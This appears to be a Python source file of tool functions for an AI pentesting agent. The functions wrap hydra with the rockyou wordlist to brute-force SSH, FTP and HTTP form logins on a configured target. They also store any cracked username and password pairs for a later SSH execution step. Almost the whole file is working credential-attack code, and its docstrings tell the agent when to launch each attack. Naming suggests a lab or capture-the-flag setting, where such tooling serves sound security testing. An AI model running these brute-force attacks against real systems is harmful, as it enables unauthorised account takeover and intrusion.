from __future__ import annotations
import asyncio
from pydantic_ai import RunContext
from deps import PentestDeps


async def _run(cmd: list[str], timeout: int = 300) -> str:
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    try:
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
        return stdout.decode(errors="replace")
    except asyncio.TimeoutError:
        proc.kill()
        return f"[TIMEOUT after {timeout}s — try a smaller wordlist]"


async def hydra_ssh(ctx: RunContext[PentestDeps], username: str) -> str:
    """
    Brute-force SSH login for a known username using hydra.

    Args:
        username: The SSH username to attack, e.g. 'admin' or 'sunset'

    Use this when you have a username but not a password. Uses rockyou.txt.
    Returns cracked credentials if found. Store any found creds in mind for ssh_exec.
    """
    cmd = [
        "hydra", "-l", username,
        "-P", ctx.deps.wordlist,
        "-t", "4", "-q",
        f"ssh://{ctx.deps.target}",
    ]
    out = await _run(cmd, timeout=300)
    # parse "login: X password: Y" from hydra output
    for line in out.splitlines():
        if "login:" in line and "password:" in line:
            parts = line.split()
            try:
                user = parts[parts.index("login:") + 1]
                pw = parts[parts.index("password:") + 1]
                ctx.deps.creds[user] = pw
                ctx.deps.note(f"hydra_ssh: cracked {user}:{pw}")
            except (ValueError, IndexError):
                pass
    return out


async def hydra_ftp(ctx: RunContext[PentestDeps], username: str) -> str:
    """
    Brute-force FTP login for a known username using hydra.

    Args:
        username: FTP username to attack

    Use after finding a username in a config or passwd file but lacking the password.
    """
    cmd = [
        "hydra", "-l", username,
        "-P", ctx.deps.wordlist,
        "-t", "4", "-q",
        f"ftp://{ctx.deps.target}",
    ]
    return await _run(cmd, timeout=300)


async def hydra_http_post(ctx: RunContext[PentestDeps], path: str, port: int,
                           user_field: str, pass_field: str,
                           username: str, fail_string: str) -> str:
    """
    Brute-force an HTTP login form using hydra.

    Args:
        path: Login form path, e.g. '/login.php'
        port: Web port
        user_field: HTML form field name for username, e.g. 'username'
        pass_field: HTML form field name for password, e.g. 'password'
        username: Username to attack
        fail_string: String present in the response on failed login, e.g. 'Invalid credentials'

    Use this on web login forms discovered by gobuster. Inspect the form HTML first
    to get correct field names.
    """
    form_data = f"{path}:{user_field}=^USER^&{pass_field}=^PASS^:F={fail_string}"
    cmd = [
        "hydra", "-l", username,
        "-P", ctx.deps.wordlist,
        "-t", "4", "-q",
        f"{ctx.deps.target}", "http-post-form", form_data,
        "-s", str(port),
    ]
    return await _run(cmd, timeout=300)
